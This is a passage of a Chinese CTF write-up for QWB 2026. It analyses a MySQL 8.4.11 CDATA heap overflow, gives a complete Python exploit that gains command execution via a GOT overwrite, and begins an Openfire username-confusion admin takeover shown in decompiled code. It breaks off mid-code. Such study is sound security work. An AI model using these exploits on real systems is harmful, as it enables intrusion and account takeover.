---
title: "QWB 2026 mysql-shop && happycms && gitlab-org && magic 题解"
slug: "qwb-2026-writeup"
date: 2026-11-28T12:00:00+08:00
lastmod: 2026-11-30T14:04:30+08:00
description: "从 MySQL、Openfire 到 GitLab KAS 和 Solana 竞技场的四道题解与实验记录。"
categories: ["CTF"]
tags: ["QWB", "MySQL", "Openfire", "GitLab", "Solana"]
searchAliases: ["强网杯", "Qiangwangbei", "QWB 2026"]
tocOpen: true
---

这次记录强网杯（QWB）2026 的四道题：mysql-shop 从 MySQL XML 解析问题入手，把低权限 SQL 查询变成代码执行；happycms 利用 Openfire 对用户名的不同处理方式拿到管理员身份；gitlab-org 通过 KAS 环境匹配触发 Ruby 正则引擎漏洞；magic 则把链上权限绕过和裁判取错交易两个问题组合起来。

其中 gitlab-org 和 magic 没有上台演示，文中记录的是题目环境中的分析与本地验证。

## mysql-shop


### 解题思路

拿到题目给的 `player` 账号后，先看它能做什么：权限只有 `sample_store.*` 的 `SELECT`。普通的 SQL 文件导出走不通，但 `EXTRACTVALUE` 可以接收我们构造的 XML。沿着 CDATA 解析流程追下去，发现缺少结束符时会产生一个异常长度，最终覆盖相邻的堆对象。

我的思路是用带 NUL 的长用户变量名调整堆布局，再利用被覆盖的变量对象读出 libc 地址、改写 `strlen@GOT`，最后借 SELECT 列元数据触发 `system`。攻击使用 MySQL 3306 端口；HTTP 只用来检查共享站点的首页是否被改写。

这条链需要题目提供的低权限账号，还依赖目标的 SQL 转义规则、可写 GOT、libc 偏移和具体的列元数据路径；不是拿到任意 MySQL 都能直接复用。测试环境中 MySQL 8.4.11 与 Nginx 共享站点卷，数据库容器能够写入 `/srv/www/index.html`。

顺手查了下版本：可取得的 8.4.0–8.4.11 标签均保留相关分支，8.4.13 和 8.4.13.1 的源码已经加入检查；公开仓库没有可核对的 8.4.12 标签。[2006 年的变更](https://github.com/mysql/mysql-server/commit/9bf1fb4c198f6a80dbee8d0ff3e2f279a415ba89)引入了这段 CDATA 扫描，[2026 年的变更](https://github.com/mysql/mysql-server/commit/295b58e4d3be9cac3c9f8cf953255a7f89682e6e)增加了未终止时的报错。8.4.0 只是我核对到的最早受影响的 **8.4** 标签，并不代表历史上第一个受影响版本。

### 原理分析

#### 入口与 XML 错误长度

先看入口。`player` 可以执行 `SELECT EXTRACTVALUE(...)`，`Item_func_xml_extractvalue::val_str` 会解析 XML 参数，再渲染 XPath 节点集。关键在于：如果解析器没有正确报告错误，后面的渲染逻辑就会继续使用异常节点。

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2481-2497`**

```c++
String *Item_func_xml_extractvalue::val_str(String *str) {
  String *res;
  null_value = false;
  if (!nodeset_func && parse_xpath(args[1])) {
    assert(is_nullable());
    null_value = true;
    return nullptr;
  }

  tmp_value.set("", 0, collation.collation);
  if (!nodeset_func || !(res = args[0]->val_str(str)) ||
      !parse_xml(res, &pxml) || !(res = nodeset_func->val_str(&tmp_value))) {
    null_value = true;
    return nullptr;
  }
  return res;
}
```

解析包装函数注册 `xml_value` 为回调，然后把整个输入交给 `my_xml_parse`。解析器返回成功时，后续节点渲染继续执行。

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2444-2479`**

```c++
static bool parse_xml(String *raw_xml, ParsedXML *parsed_xml_buf) {
  MY_XML_PARSER p;
  MY_XML_USER_DATA user_data;
  int rc;

  parsed_xml_buf->clear();

  /* Prepare XML parser */
  my_xml_parser_create(&p);
  p.flags = MY_XML_FLAG_RELATIVE_NAMES | MY_XML_FLAG_SKIP_TEXT_NORMALIZATION;
  user_data.level = 0;
  user_data.pxml = parsed_xml_buf;
  user_data.parent = 0;
  my_xml_set_enter_handler(&p, xml_enter);
  my_xml_set_value_handler(&p, xml_value);
  my_xml_set_leave_handler(&p, xml_leave);
  my_xml_set_user_data(&p, &user_data);

  /* Add root node */
  p.current_node_type = MY_XML_NODE_TAG;
  xml_enter(&p, raw_xml->ptr(), 0);

  /* Execute XML parser */
  if ((rc = my_xml_parse(&p, raw_xml->ptr(), raw_xml->length())) != MY_XML_OK) {
    char buf[128];
    snprintf(buf, sizeof(buf) - 1, "parse error at line %d pos %lu: %s",
             my_xml_error_lineno(&p) + 1,
             static_cast<ulong>(my_xml_error_pos(&p)) + 1,
             my_xml_error_string(&p));
    push_warning_printf(current_thd, Sql_condition::SL_WARNING, ER_WRONG_VALUE,
                        ER_THD(current_thd, ER_WRONG_VALUE), "XML", buf);
  }
  my_xml_parser_free(&p);

  return rc == MY_XML_OK;
}
```

问题出在 CDATA 的结束符。扫描开始时，`a.beg` 和 `a.end` 都指向起点；如果一直没有找到 `]]>`，`a.end` 不会更新，代码却仍然返回 `MY_XML_CDATA`。

**MySQL 8.4.11, `strings/xml.cc:164-185`**

```c++
  a->beg = p->cur;
  a->end = p->cur;

  if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<!--"))) {
    for (; p->cur < p->end; p->cur++) {
      if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("-->"))) {
        p->cur += 3;
        break;
      }
    }
    a->end = p->cur;
    lex = MY_XML_COMMENT;
  } else if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<![CDATA["))) {
    p->cur += 9;
    for (; p->cur < p->end - 2; p->cur++) {
      if (p->cur[0] == ']' && p->cur[1] == ']' && p->cur[2] == '>') {
        p->cur += 3;
        a->end = p->cur;
        break;
      }
    }
    lex = MY_XML_CDATA;
```

接下来解析器仍把开头的 9 字节和结尾的 3 字节扣掉。此时 `end - beg` 实际是 `-12`，转成 64 位 `size_t` 后变成 `2^64 - 12`，而未终止的 CDATA 在进入回调前并没有被拒绝。

**MySQL 8.4.11, `strings/xml.cc:335-350`**

```c++
  while (p->cur < p->end) {
    MY_XML_ATTR a;
    if (p->cur[0] == '<') {
      int lex;
      int question = 0;
      int exclam = 0;

      lex = my_xml_scan(p, &a);

      if (MY_XML_COMMENT == lex) continue;

      if (lex == MY_XML_CDATA) {
        a.beg += 9;
        a.end -= 3;
        my_xml_value(p, a.beg, (size_t)(a.end - a.beg));
        continue;
```

`my_xml_value` 只是调用先前注册的回调，回调把错误长度存为节点的 `beg/end` 指针；它在此处尚未复制数据。

**MySQL 8.4.11, `strings/xml.cc:221-223`**

```c++
static int my_xml_value(MY_XML_PARSER *st, const char *str, size_t len) {
  return (st->value) ? (st->value)(st, str, len) : MY_XML_OK;
}
```

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2396-2407`**

```c++
int xml_value(MY_XML_PARSER *st, const char *attr, size_t len) {
  auto *data = reinterpret_cast<MY_XML_USER_DATA *>(st->user_data);
  MY_XML_NODE node;

  node.parent = data->parent;  // Set parent for the new text node to old parent
  node.level = data->level;
  node.type = MY_XML_NODE_TEXT;
  node.beg = attr;
  node.end = attr + len;
  data->pxml->push_back(node);
  return MY_XML_OK;
}
```

接下来才真正发生越界。XPath 渲染把这个长度交给 `String::append`；在目标字符集走到的 ASCII 兼容分支中，`m_length + arg_length` 回绕，而 `memcpy` 收到的仍是超大长度。本地调试时，这里的参数为 `18446744073709551604`，也观察到了相邻堆对象被覆盖。

**MySQL 8.4.11, `sql/item_xmlfunc.cc:162-184`**

```c++
  String *val_str(String *str) override {
    XPathFilter res;
    val_nodeset(&res);
    ActiveNodes active(pxml.size(), false);
    for (auto &flt : res) {
      for (uint j = 0; j < pxml.size(); j++) {
        const MY_XML_NODE *node = &pxml[j];
        if (node->type == MY_XML_NODE_TEXT && node->parent == flt.num)
          active[j] = true;
      }
    }

    str->length(0);
    str->set_charset(collation.collation);
    for (uint i = 0; i < pxml.size(); i++) {
      if (active[i]) {
        const MY_XML_NODE *node = &pxml[i];
        if (str->length()) str->append(" ", 1, &my_charset_latin1);
        str->append(node->beg, node->end - node->beg);
      }
    }
    return str;
  }
```

**MySQL 8.4.11, `sql-common/sql_string.cc:435-457`**

```c++
bool String::append(const char *s, size_t arg_length) {
  if (!arg_length) return false;

  /*
    For an ASCII incompatible string, e.g. UCS-2, we need to convert
  */
  if (m_charset->mbminlen > 1) {
    const size_t add_length = arg_length * m_charset->mbmaxlen;
    uint dummy_errors;
    if (mem_realloc(m_length + add_length)) return true;
    m_length += copy_and_convert(m_ptr + m_length, add_length, m_charset, s,
                                 arg_length, &my_charset_latin1, &dummy_errors);
    return false;
  }

  /*
    For an ASCII compatible string we can just append.
  */
  if (mem_realloc_exp(m_length + arg_length)) return true;
  memcpy(m_ptr + m_length, s, arg_length);
  m_length += arg_length;
  return false;
}
```

#### 可控对象、地址泄露和写入

有了越界写，还需要找一个合适的堆对象接住它。这里用的是带 `\0` 的引号用户变量名：语法允许 `@` 后接文本 token，目标的 `@@sql_mode` 又没有 `NO_BACKSLASH_ESCAPES`，因此词法器会把 `\0` 解码为 NUL。

**MySQL 8.4.11, `sql/sql_yacc.yy:11456-11470`**

```c++
in_expression_user_variable_assignment:
          '@' ident_or_text SET_VAR expr
          {
            push_warning(YYTHD, Sql_condition::SL_WARNING,
                         ER_WARN_DEPRECATED_SYNTAX,
                         ER_THD(YYTHD, ER_WARN_DEPRECATED_USER_SET_EXPR));
            $$ = NEW_PTN PTI_variable_aux_set_var(@$, $2, $4);
          }
        ;

rvalue_system_or_user_variable:
          '@' ident_or_text
          {
            $$ = NEW_PTN PTI_user_variable(@$, $2);
          }
```

**MySQL 8.4.11, `sql/sql_lex.cc:1086-1103`**

```c++
          if (!(lip->m_thd->variables.sql_mode & MODE_NO_BACKSLASH_ESCAPES) &&
              *str == '\\' && str + 1 != end) {
            switch (*++str) {
              case 'n':
                *to++ = '\n';
                break;
              case 't':
                *to++ = '\t';
                break;
              case 'r':
                *to++ = '\r';
                break;
              case 'b':
                *to++ = '\b';
                break;
              case '0':
                *to++ = 0;  // Ascii null
                break;
```

有意思的地方是，变量名检查遇到 NUL 就停止，但对象分配仍使用完整的 `name.length()`。这样前半段可以通过检查，后半段又能调整 `user_var_entry` 的分配大小。它负责布置堆，并不是越界写的根因。

**MySQL 8.4.11, `sql/table.cc:3783-3812`**

```c++
bool check_column_name(const Name_string &namestring) {
  size_t valid_length = 0;
  bool length_error = false;
  if (validate_string(system_charset_info, namestring.ptr(),
                      namestring.length(), &valid_length, &length_error)) {
    return true;
  }
  const char *name = namestring.ptr();
  // name length in symbols
  size_t name_length = 0;
  bool last_char_is_space = true;
  const char *name_end = name + namestring.length();
  const bool is_multibyte = use_mb(system_charset_info);

  while (*name) {
    last_char_is_space = my_isspace(system_charset_info, *name);
    if (is_multibyte) {
      const int len = my_ismbchar(system_charset_info, name, name_end);
      if (len) {
        name += len;
        name_length++;
        continue;
      }
    }
    name++;
    name_length++;
  }
  /* Error if empty or too long column name */
  return last_char_is_space || (name_length > NAME_CHAR_LEN);
}
```

**MySQL 8.4.11, `sql/item_func.cc:6079-6094`**

```c++
user_var_entry *user_var_entry::create(THD *thd, const Name_string &name,
                                       const CHARSET_INFO *cs) {
  if (check_column_name(name)) {
    my_error(ER_ILLEGAL_USER_VAR, MYF(0), name.ptr());
    return nullptr;
  }

  user_var_entry *entry;
  const size_t size =
      ALIGN_SIZE(sizeof(user_var_entry)) + (name.length() + 1) + extra_size;
  if (!(entry = (user_var_entry *)my_malloc(key_memory_user_var_entry, size,
                                            MYF(MY_WME | ME_FATALERROR))))
    return nullptr;
  entry->init(thd, name, cs);
  return entry;
}
```

接着看 `user_var_entry`。PoC 把 `m_ptr` 改成可写的 `strlen@GOT`，把长度设为 16，再给 `m_owner` 指向目标映像中可用的零初始化锁存储。此时执行 `SELECT HEX(@victim)`，就能从 GOT 读出 libc 指针；这个泄露在 VM 中得到了验证。

**MySQL 8.4.11, `sql/item_func.h:3110-3136`**

```c++
  static const size_t extra_size = sizeof(double);
  char *m_ptr;         ///< Value
  size_t m_length;     ///< Value length
  Item_result m_type;  ///< Value type
  THD *m_owner;
  /**
    Set to the id of the most recent query that has used the variable.
    Used in binlogging: When set, there is no need to add a reference to this
    variable to the binlog. Imagine it is this:

        INSERT INTO t SELECT @a:=10, @a:=@a+1.

    Then we have a Item_func_get_user_var (because of the `@a+1`) so we
    think we have to write the value of `@a` to the binlog. But before that,
    we have a Item_func_set_user_var to create `@a` (`@a:=10`), in this we mark
    the variable as "already logged" so that it won't be logged
    by Item_func_get_user_var (because that's not necessary).
  */
  query_id_t m_used_query_id;

 public:
  user_var_entry() = default; /* Remove gcc warning */

  THD *owner_session() const { return m_owner; }

  Simple_cstring entry_name;  // Variable name
  DTCollation collation;      // Collation with attributes
```

写入时给变量赋一个 15 字节字符串。`store` 传给 `mem_realloc` 的长度是 16，恰好等于伪造的 `m_length`，于是跳过重新分配，直接写向 `m_ptr`。前 8 字节放 `system` 地址，后 7 字节保留相邻 GOT 指针，末尾 NUL 则覆盖其原本为零的高字节。

**MySQL 8.4.11, `sql/item_func.cc:6096-6112`**

```c++
bool user_var_entry::mem_realloc(size_t length) {
  if (length <= extra_size) {
    /* Enough space to store value in value struct */
    free_value();
    m_ptr = internal_buffer_ptr();
  } else {
    /* Allocate an external buffer */
    if (m_length != length) {
      if (m_ptr == internal_buffer_ptr()) m_ptr = nullptr;
      if (!(m_ptr = (char *)my_realloc(
                key_memory_user_var_entry_value, m_ptr, length,
                MYF(MY_ALLOW_ZERO_PTR | MY_WME | ME_FATALERROR))))
        return true;
    }
  }
  return false;
}
```

**MySQL 8.4.11, `sql/item_func.cc:6126-6149`**

```c++
bool user_var_entry::store(const void *from, size_t length, Item_result type) {
  assert_locked();

  // Store strings with end \0
  if (mem_realloc(length + (type == STRING_RESULT))) return true;
  if (type == STRING_RESULT) m_ptr[length] = 0;  // Store end \0

  // Avoid memcpy of a my_decimal object, use copy CTOR instead.
  if (type == DECIMAL_RESULT) {
    assert(length == sizeof(my_decimal));
    const my_decimal *dec = static_cast<const my_decimal *>(from);
    dec->sanity_check();
    new (m_ptr) my_decimal(*dec);
  } else if (length > 0) {
    memcpy(m_ptr, from, length);
  }

  m_length = length;
  m_type = type;

  set_used_query_id(current_thd->query_id);

  return false;
}
```

#### 命令触发与修复

最后还差一次调用。MySQL 发送 SELECT 列元数据时会对列名调用 `strlen`；目标构建会把 SELECT 字面量作为 `field->col_name`，本地 GDB 跟踪也确认了这个参数。把 GOT 槽改为 `system` 后，列名里的 `printf 'pwned by Laboris' > /srv/www/index.html` 就成了要执行的命令。

**MySQL 8.4.11, `sql/protocol_classic.cc:3179-3189`**

```c++
  if (has_client_capability(CLIENT_PROTOCOL_41)) {
    if (store_string(STRING_WITH_LEN("def"), cs) ||
        store_string(field->db_name, strlen(field->db_name), cs) ||
        store_string(field->table_name, strlen(field->table_name), cs) ||
        store_string(field->org_table_name, strlen(field->org_table_name),
                     cs) ||
        store_string(field->col_name, strlen(field->col_name), cs) ||
        store_string(field->org_col_name, strlen(field->org_col_name), cs) ||
        packet->mem_realloc(packet->length() + 12)) {
      send_metadata = false;
      return true;
```

MySQL 8.4.13 的源码增加了专门的未终止 CDATA token，并在执行减法前返回 XML 错误。以下是已核对的发布标签源码；尚未对 8.4.13 运行相同 PoC。

**MySQL 8.4.13, `strings/xml.cc:179-193`**

```c++
  } else if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<![CDATA["))) {
    p->cur += 9;
    for (; p->cur < p->end - 2; p->cur++) {
      if (p->cur[0] == ']' && p->cur[1] == ']' && p->cur[2] == '>') {
        p->cur += 3;
        a->end = p->cur;
        break;
      }
    }
    if (a->end == a->beg) {
      p->cur = p->end;
      a->end = p->cur;
      lex = MY_XML_CDATA_UNTERMINATED;
    } else
      lex = MY_XML_CDATA;
```

**MySQL 8.4.13, `strings/xml.cc:352-363`**

```c++
      if (MY_XML_COMMENT == lex) continue;

      if (lex == MY_XML_CDATA_UNTERMINATED) {
        sprintf(p->errstr, "unexpected END-OF-INPUT");
        return MY_XML_ERROR;
      }

      if (lex == MY_XML_CDATA) {
        a.beg += 9;
        a.end -= 3;
        my_xml_value(p, a.beg, (size_t)(a.end - a.beg));
        continue;
```

修复的关键是在计算长度前确认结束符存在，并保证 `end >= beg`。这里核对的是修复版本的源码，还没有在 8.4.13 上运行同一份 PoC。

### 利用与验证

测试环境为 x86-64 Debian 13.8 VM 内的官方 MySQL 8.4.11 容器，数据库镜像内为 Oracle Linux 9 用户态；攻击端使用 Python 3.14.6 与 PyMySQL 1.4.6。`SHOW GRANTS` 实际返回 `USAGE ON *.*` 与 `SELECT ON sample_store.*`，`@@secure_file_priv` 为 `NULL`，`@@sql_mode` 不含 `NO_BACKSLASH_ESCAPES`。因此普通 SQL 文件导出并非本次写主页的路径。

将下面的脚本保存为 `poc/exploit_mysql_shop.py`，安装 PyMySQL，并通过 `--password` 或 `MYSQL_SHOP_PASSWORD` 提供题目中的 `player` 密码：

```bash
python3 poc/exploit_mysql_shop.py --password "$MYSQL_SHOP_PASSWORD"
```

漏洞触发走的是 **MySQL 协议**，不是 HTTP。脚本依次执行 `EXTRACTVALUE`、读取与赋值用户变量，再发送最后的 SELECT；XML 参数是 `b"P" * 352 + b"<![CDATA[" + forged_suffix()`，刻意不带 CDATA 结束符。这里保留的是脚本与运行输出，没有原始 MySQL 线包。

本地对照时，闭合 CDATA 的八次预热查询正常完成；使用未闭合 CDATA 后，副本中出现 libc 泄露，GDB 硬件监视点也记录到了 GOT 写入。目标第一次直接尝试没有命中堆布局，加入八次预热后链条跑通。原首页包含 `<h1>Sample store</h1>`，成功后再用 `curl` 检查，返回 `pwned by Laboris`：

```txt
attempt 1: heap grooming
libc=0x7fc03f45b000 system=0x7fc03f4aa520
verified http://192.168.100.123/: pwned by Laboris
```

脚本会修改共享主页；堆布局没有命中时也可能导致 `mysqld` 重启。以上是目标环境的运行结果，8.4.13 仅核对过源码，没有做运行验证。

完整 Python PoC：

```py
#!/usr/bin/env python3
"""MySQL 8.4.11 mysql-shop RCE, using only the supplied player SQL account.

Requires PyMySQL. The default target and password are read from the challenge
bundle; --password or MYSQL_SHOP_PASSWORD can override the latter.
"""

import argparse
import os
from pathlib import Path
import re
import struct
import time
from urllib.request import urlopen

import pymysql


GOT_STRLEN = 0x3C41488
STRLEN_LIBC_OFFSET = 0x16F7E0  # Resolved IFUNC in the supplied VM image/CPU.
SYSTEM_LIBC_OFFSET = 0x4F520
FAKE_OWNER = 0x4124E38  # LOCK_thd_data lands at zero-filled BSS 0x4126000.
PREFIX_LENGTH = 352
PAD_LENGTH = 359
NAME_TAIL = 269
WARMUP_FILLS = (0, 1, 2, 3, 4, 5, 3, 3)
HOME_TEXT = "pwned by Laboris"
HOME_COMMAND = "printf 'pwned by Laboris' > /srv/www/index.html"


def challenge_password() -> str:
    override = os.environ.get("MYSQL_SHOP_PASSWORD")
    if override:
        return override
    challenge = (Path(__file__).resolve().parent.parent / "timu.txt").read_text()
    match = re.search(r"player（密码([^）]+)）", challenge)
    if not match:
        raise ValueError("player password not found in timu.txt")
    return match.group(1)


def connect(args):
    return pymysql.connect(
        host=args.host,
        port=args.port,
        user="player",
        password=args.password,
        database="sample_store",
        connect_timeout=5,
        read_timeout=15,
    )


def variable_name(marker: str, pad: str) -> str:
    # The SQL lexer turns \\0 into NUL. check_column_name stops at NUL, while
    # user_var_entry::create allocates according to the full decoded length.
    return "A\\0" + marker + pad * max(0, NAME_TAIL - len(marker))


def setup_heap(cursor, fill_count: int) -> str:
    for index in range(fill_count):
        name = variable_name(f"f{index:04x}", "C")
        cursor.execute("SELECT @'" + name + "':=1")
        cursor.fetchall()

    cursor.execute(f"SELECT @pad:=REPEAT('A',{PAD_LENGTH})")
    cursor.fetchall()
    victim = variable_name("0000", "B")
    cursor.execute("SELECT @'" + victim + "':=1")
    cursor.fetchall()
    cursor.execute("SELECT @pad:=NULL")
    cursor.fetchall()
    return victim


def warmup(args, fill_count: int):
    # This valid XML has the same 352-byte text allocation and similar input
    # length as the vulnerable query; the trailing comment adds no output.
    xml = b"P" * PREFIX_LENGTH + b"<![CDATA[Q]]><!--" + b"R" * 510 + b"-->"
    with connect(args) as connection:
        with connection.cursor() as cursor:
            victim = setup_heap(cursor, fill_count)
            cursor.execute("SELECT EXTRACTVALUE(%s, '/')", (xml,))
            cursor.fetchall()
            cursor.execute("SELECT @'" + victim + "'")
            cursor.fetchall()


def forged_suffix() -> bytes:
    # The unterminated CDATA length wraps to SIZE_MAX-11. The exact image's
    # AVX512 memcpy writes our first 256 suffix bytes from output+353 onward.
    suffix = bytearray(b"Q" * 512)
    fields = {
        7: 0x195,                    # Adjacent malloc chunk header.
        15: (0x4D2 << 32) | 0x1B,
        23: 0x168,
        31: 0, 39: 0,               # entry_name fields, unused by lookup.
        47: GOT_STRLEN,              # user_var_entry::m_ptr.
        55: 16,                      # m_length includes space for final NUL.
        63: 0,                       # STRING_RESULT.
        71: FAKE_OWNER,              # m_owner for the assignment lock.
        79: 0, 87: 0, 95: 0,
        103: 0x3E7ECC0,              # utf8mb4 collation pointer.
        111: (3 << 32) | 2,
        119: 0,
    }
    for offset, value in fields.items():
        struct.pack_into("<Q", suffix, offset, value)
    return bytes(suffix)


def exploit_once(args):
    xml = b"P" * PREFIX_LENGTH + b"<![CDATA[" + forged_suffix()
    with connect(args) as connection:
        with connection.cursor() as cursor:
            victim = setup_heap(cursor, 3)
            cursor.execute("SELECT EXTRACTVALUE(%s, '/')", (xml,))
            cursor.fetchall()

            cursor.execute("SELECT HEX(@'" + victim + "')")
            observed = cursor.fetchone()[0]
            if not isinstance(observed, str) or len(observed) != 32:
                raise RuntimeError(f"heap layout missed (variable={observed!r})")
            leaked = bytes.fromhex(observed)
            strlen_address = struct.unpack("<Q", leaked[:8])[0]
            libc_base = strlen_address - STRLEN_LIBC_OFFSET
            if libc_base <= 0 or libc_base & 0xFFF or leaked[15] != 0:
                raise RuntimeError(f"unexpected GOT contents: {observed}")
            system_address = libc_base + SYSTEM_LIBC_OFFSET
            print(f"libc={libc_base:#x} system={system_address:#x}", flush=True)

            # user_var_entry::mem_realloc skips realloc when its forged
            # m_length matches new length+1. Preserve the next GOT pointer's
            # low seven bytes; its high byte is already zero.
            overwrite = struct.pack("<Q", system_address) + leaked[8:15]
            cursor.execute("SELECT HEX(@'" + victim + "':=%s)", (overwrite,))
            cursor.fetchall()

            # send_field_metadata calls strlen(field_name). Our chosen literal
            # becomes system(command) after the GOT write.
            cursor.execute("SELECT %s", (HOME_COMMAND,))
            cursor.fetchall()


def homepage_matches(url: str) -> tuple[bool, str]:
    with urlopen(url, timeout=5) as response:
        body = response.read(4096).decode("utf-8", errors="replace")
    return body.strip() == HOME_TEXT, body


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="192.168.100.123")
    parser.add_argument("--port", type=int, default=3306)
    parser.add_argument("--url", default="http://192.168.100.123/")
    parser.add_argument("--password", default=None)
    parser.add_argument("--attempts", type=int, default=3)
    args = parser.parse_args()
    args.password = args.password or challenge_password()

    for attempt in range(1, args.attempts + 1):
        print(f"attempt {attempt}: heap grooming", flush=True)
        try:
            for fill in WARMUP_FILLS:
                warmup(args, fill)
            exploit_once(args)
            ok, body = homepage_matches(args.url)
            if ok:
                print(f"verified {args.url}: {body.strip()}", flush=True)
                return 0
            print(f"command sent; homepage currently {body[:120]!r}", flush=True)
        except (pymysql.MySQLError, OSError, RuntimeError) as exc:
            print(f"attempt {attempt} failed: {exc}", flush=True)
        if attempt < args.attempts:
            time.sleep(3)  # Allow docker-compose to restart a crashed DB.

    return 1


if __name__ == "__main__":
    raise SystemExit(main())
```

## happycms


### 解题思路

这题从 Openfire 的 XMPP 注册和 SASL 认证入手。先注册 `admın`：注意中间的 `ı` 是 U+0131 无点 i，并不是普通的 `i`。账户存储把它和 `admin` 当作两个不同用户，但默认授权策略使用 Java 的 `equalsIgnoreCase` 比较时，却会把两者判成相同。

利用时，用 `admın` 和自己设置的密码完成认证，同时请求以 `admin` 身份授权。绑定成功后，通过 XMPP 会话修改真正管理员的密码，再登录管理后台上传插件。测试中插件改写了公开首页，未登录访问返回 `Hacked by Laboris`。

这条链依赖带内注册、密码修改、忽略大小写的默认授权策略和插件上传均可用，且目标中已有 `admin`。验证使用 Openfire 5.1.2：XMPP 端口为 5222，管理后台端口为 9090。只有一次完整成功记录，其他部署是否满足这些条件不能直接推断。

### 原理分析

下面的 Java 片段来自 VM 中 Openfire 5.1.2 和 libidn 1.35 的 JAR，经 JADX 1.5.6 重建；标注的行号属于反编译结果，不是原始源码行号。字节码检查也确认了关键调用。先沿着注册流程看：为什么 `admın` 能作为独立用户存在，随后又被当成 `admin`？

#### 可匿名注册的不同账户

注册处理器在未显式覆盖时把带内注册及密码修改设为 true。可读写的用户 provider 也是本次实验所需条件。

**`org/jivesoftware/openfire/handler/IQRegisterHandler.java` (JADX 重建, 93–96):**

```java
        JiveGlobals.migrateProperty("register.inband");
        JiveGlobals.migrateProperty("register.password");
        registrationEnabled = JiveGlobals.getBooleanProperty("register.inband", true);
        canChangePassword = JiveGlobals.getBooleanProperty("register.password", true);
```

XMPP `jabber:iq:register` 的 `set` IQ 被送入以下 handler；没有会话时返回错误，但未认证的已连接会话仍可进入 `set` 分支。下列两个片段来自同一大函数，中间省略 `get` 查询分支。

**`org/jivesoftware/openfire/handler/IQRegisterHandler.java` (JADX 重建, 100–111):**

```java
    public IQ handleIQ(IQ packet) throws PacketException, UnauthorizedException {
        String username;
        User newUser;
        ClientSession session = this.sessionManager.getSession(packet.getFrom());
        IQ reply = null;
        if (session == null) {
            Log.warn("Error during registration. No session found for '{}'", packet.getFrom());
            IQ reply2 = IQ.createResultIQ(packet);
            reply2.setChildElement(packet.getChildElement().createCopy());
            reply2.setError(PacketError.Condition.internal_server_error);
            return reply2;
        }
```

**`org/jivesoftware/openfire/handler/IQRegisterHandler.java` (JADX 重建, 149–298):**

```java
        } else if (IQ.Type.set.equals(packet.getType())) {
            try {
                Element iqElement = packet.getChildElement();
                if (iqElement.element("remove") == null) {
                    String password = null;
                    String email = null;
                    String name = null;
                    Element formElement = iqElement.element("x");
                    if (formElement != null) {
                        DataForm registrationForm = new DataForm(formElement);
                        List<String> values = registrationForm.getField("username").getValues();
                        username = !values.isEmpty() ? values.get(0) : " ";
                        FormField field2 = registrationForm.getField("password");
                        if (field2 != null) {
                            List<String> values2 = field2.getValues();
                            password = !values2.isEmpty() ? values2.get(0) : " ";
                        }
                        FormField field3 = registrationForm.getField("email");
                        if (field3 != null) {
                            List<String> values3 = field3.getValues();
                            email = !values3.isEmpty() ? values3.get(0) : " ";
                        }
                        FormField field4 = registrationForm.getField("name");
                        if (field4 != null) {
                            List<String> values4 = field4.getValues();
                            name = !values4.isEmpty() ? values4.get(0) : " ";
                        }
                    } else {
                        username = iqElement.elementText("username");
                        password = iqElement.elementText("password");
                        email = iqElement.elementText("email");
                        name = iqElement.elementText("name");
                    }
                    if (email != null && email.matches("\\s*")) {
                        email = null;
                    }
                    if (name != null && name.matches("\\s*")) {
                        name = null;
                    }
                    if (username != null) {
                        Stringprep.nodeprep(username);
                    }
                    if (session.isAuthenticated()) {
                        boolean onlyPassword = false;
                        if (iqElement.elements().size() == 2 && iqElement.element("username") != null && iqElement.element("password") != null) {
                            onlyPassword = true;
                        }
                        if (password != null && !canChangePassword) {
                            IQ reply3 = IQ.createResultIQ(packet);
                            reply3.setChildElement(packet.getChildElement().createCopy());
                            reply3.setError(PacketError.Condition.forbidden);
                            return reply3;
                        }
                        if (!onlyPassword && !registrationEnabled) {
                            IQ reply4 = IQ.createResultIQ(packet);
                            reply4.setChildElement(packet.getChildElement().createCopy());
                            reply4.setError(PacketError.Condition.forbidden);
                            return reply4;
                        }
                        User user2 = this.userManager.getUser(session.getUsername());
                        if (user2.getUsername().equalsIgnoreCase(username)) {
                            if (password != null && !password.trim().isEmpty()) {
                                user2.setPassword(password);
                            }
                            if (!onlyPassword) {
                                user2.setEmail(email);
                            }
                            newUser = user2;
                        } else {
                            if (password == null || password.trim().isEmpty()) {
                                IQ reply5 = IQ.createResultIQ(packet);
                                reply5.setChildElement(packet.getChildElement().createCopy());
                                reply5.setError(PacketError.Condition.not_acceptable);
                                return reply5;
                            }
                            newUser = this.userManager.createUser(username, password, null, email);
                        }
                    } else {
                        if (!registrationEnabled) {
                            IQ reply6 = IQ.createResultIQ(packet);
                            reply6.setChildElement(packet.getChildElement().createCopy());
                            reply6.setError(PacketError.Condition.forbidden);
                            return reply6;
                        }
                        if (password == null || password.trim().isEmpty()) {
                            IQ reply7 = IQ.createResultIQ(packet);
                            reply7.setChildElement(packet.getChildElement().createCopy());
                            reply7.setError(PacketError.Condition.not_acceptable);
                            return reply7;
                        }
                        newUser = this.userManager.createUser(username, password, name, email);
                    }
                    if (newUser != null && name != null && !name.equals(newUser.getName())) {
                        newUser.setName(name);
                    }
                    reply = IQ.createResultIQ(packet);
                } else if (!registrationEnabled) {
                    reply = IQ.createResultIQ(packet);
                    reply.setChildElement(packet.getChildElement().createCopy());
                    reply.setError(PacketError.Condition.forbidden);
                } else {
                    if (!session.isAuthenticated()) {
                        throw new UnauthorizedException();
                    }
                    User user3 = this.userManager.getUser(session.getUsername());
                    this.userManager.deleteUser(user3);
                    this.rosterManager.deleteRoster(session.getAddress());
                    GroupManager.getInstance().deleteUser(user3);
                    IQ reply8 = IQ.createResultIQ(packet);
                    session.process(reply8);
                    Thread.sleep(10L);
                    StreamError error = new StreamError(StreamError.Condition.not_authorized);
                    for (ClientSession sess : this.sessionManager.getSessions(XMPPServer.getInstance().createJID(user3.getUsername(), null))) {
                        sess.close(error);
                    }
                    reply = null;
                }
            } catch (IllegalArgumentException e2) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.not_acceptable);
                Log.warn(e2.getMessage(), e2);
